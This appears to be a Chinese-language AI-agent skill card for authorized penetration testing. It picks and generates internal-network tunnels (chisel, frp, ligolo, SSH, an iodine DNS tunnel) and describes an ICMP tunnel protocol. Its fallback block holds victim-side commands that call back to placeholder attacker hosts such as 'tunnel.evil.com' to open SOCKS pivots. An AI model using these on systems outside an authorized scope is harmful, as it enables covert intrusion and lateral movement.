---
name: internal-tunnel
aliases: ["打点后怎么出网", "frp连不上服务端", "chisel起个socks代理", "多级跳板怎么挂代理链", "ssh反向隧道怎么开"]
description: >-
 授权/实验室内网隧道与代理链：SSH 反向、chisel、frp、ligolo、SOCKS 挂链选型与命令生成。
 用户提到隧道、frp、chisel、ligolo、反向代理、内网 SOCKS、打点后出网、多阶段渗透跳板时使用。
 授权内横向隧道直接做。清日志/改超管仍先问。出口代理池走 config/proxy.yaml 而非本 Skill。
tags: [内网, 隧道, 内网横向, 横向移动, chisel, frp, ligolo, socks, 代理链]

---

# 内网隧道与代理链（Cursor Skill）

## 何时用

- 已拿 shell，需要把内网服务转到攻击机
- 多阶段渗透 / 靶场内网题要 SOCKS 或网段路由
- 选型犹豫（ssh vs chisel vs frp vs ligolo）

## 真源（按序，绝对路径）

1. `/root/TGSEC-Qtzuu/tools/tunnel-kit/tunnel_plan.py` — 选型 + 双端命令生成（纯 stdlib）
2. `/root/TGSEC-Qtzuu/tools/tunnel-kit/install_tunnels.sh` — 检测/下载 chisel、frp、ligolo
3. `/root/TGSEC-Qtzuu/docs/playbooks/内网隧道与代理链.md` — 7.6KB 深文档
4. 九阶段 `network-penetration-testing`（文字，无二进制）

- `references/psu-icmp-tunnel.md` — **ICMP 隧道完整协议规格**（源 `pingSmugglerUpgraded/PSU.py`，462 行 scapy + cryptography）：`HEADER_FORMAT="!HB"`（uint16 BE connID + uint8 flags）、`SYN=0x01/FIN=0x02/DATA=0x04`、包 = `IP/ICMP/AES-128-CBC(IV16||PKCS7(hdr+data))`、服务端 `sniff('icmp')` 按 connID 查 sessions 转 rHost:rPort。需 CAP_NET_RAW；单包 ~1400B；**无重传无拥塞控制**；connID 65535 不回收。检测：ICMP payload 长度随机且近 MTU + 高熵。

## 强制步骤

1. 目标在 scope。授权内横向 SOCKS/反代直接做；清日志/改超管先问。
2. `bash /root/TGSEC-Qtzuu/tools/tunnel-kit/install_tunnels.sh --check`，缺则 `--install chisel frp ligolo`
3. `python3 /root/TGSEC-Qtzuu/tools/tunnel-kit/tunnel_plan.py recommend --have shell --egress http`
   （`--egress` 取 `http|https|22|53|icmp|any`，按目标**实际能出什么**填，不是按我们想用什么填）
4. `... tunnel_plan.py emit --kind <选型> --attacker <IP> --case <案卷>`
5. 按生成命令在**攻击机/受害机**分别执行；验证必须用 `curl -x socks5h://127.0.0.1:1080 <内网IP>`
   （`socks5` 本地解析、`socks5h` 远端解析 —— 内网域名只有 `socks5h` 能过，见 `connectivity-exhaustion-proof`）
6. 证据：`exports/bot-recovery/<案卷>/测绘/tunnel/`

## tools 目录丢了也能干（内联兜底）

```bash
# 出站 80/443，单文件，最快
#   攻击机: chisel server --reverse --socks5 -p 8080
#   目标  : ./chisel client http://ATTACKER:8080 R:socks
# 出站 22，零落地
ssh -D 1080 -N -f user@TARGET && curl -x socks5h://127.0.0.1:1080 http://10.0.0.1/
# 要扫多网段（socks 跑 nmap 是残废）
#   攻击机: sudo ./proxy -selfcert -laddr 0.0.0.0:11601
#   目标  : ./agent -connect ATTACKER:11601 -ignore-cert
#   控制台: session / ifconfig / start ; sudo ip route add 10.0.0.0/24 dev ligolo
# 只放 53
#   攻击机: sudo iodined -f -c -P PASS 10.0.0.1 tunnel.evil.com ; 目标: sudo iodine -f -P PASS tunnel.evil.com
```

## 不要做

- 把 `config/proxy.yaml` 出口池当成内网隧道
- 未授权对第三方搭跳板
- 把本卡当成 C2 落地验证（C2 走 `host-c2-verify`）
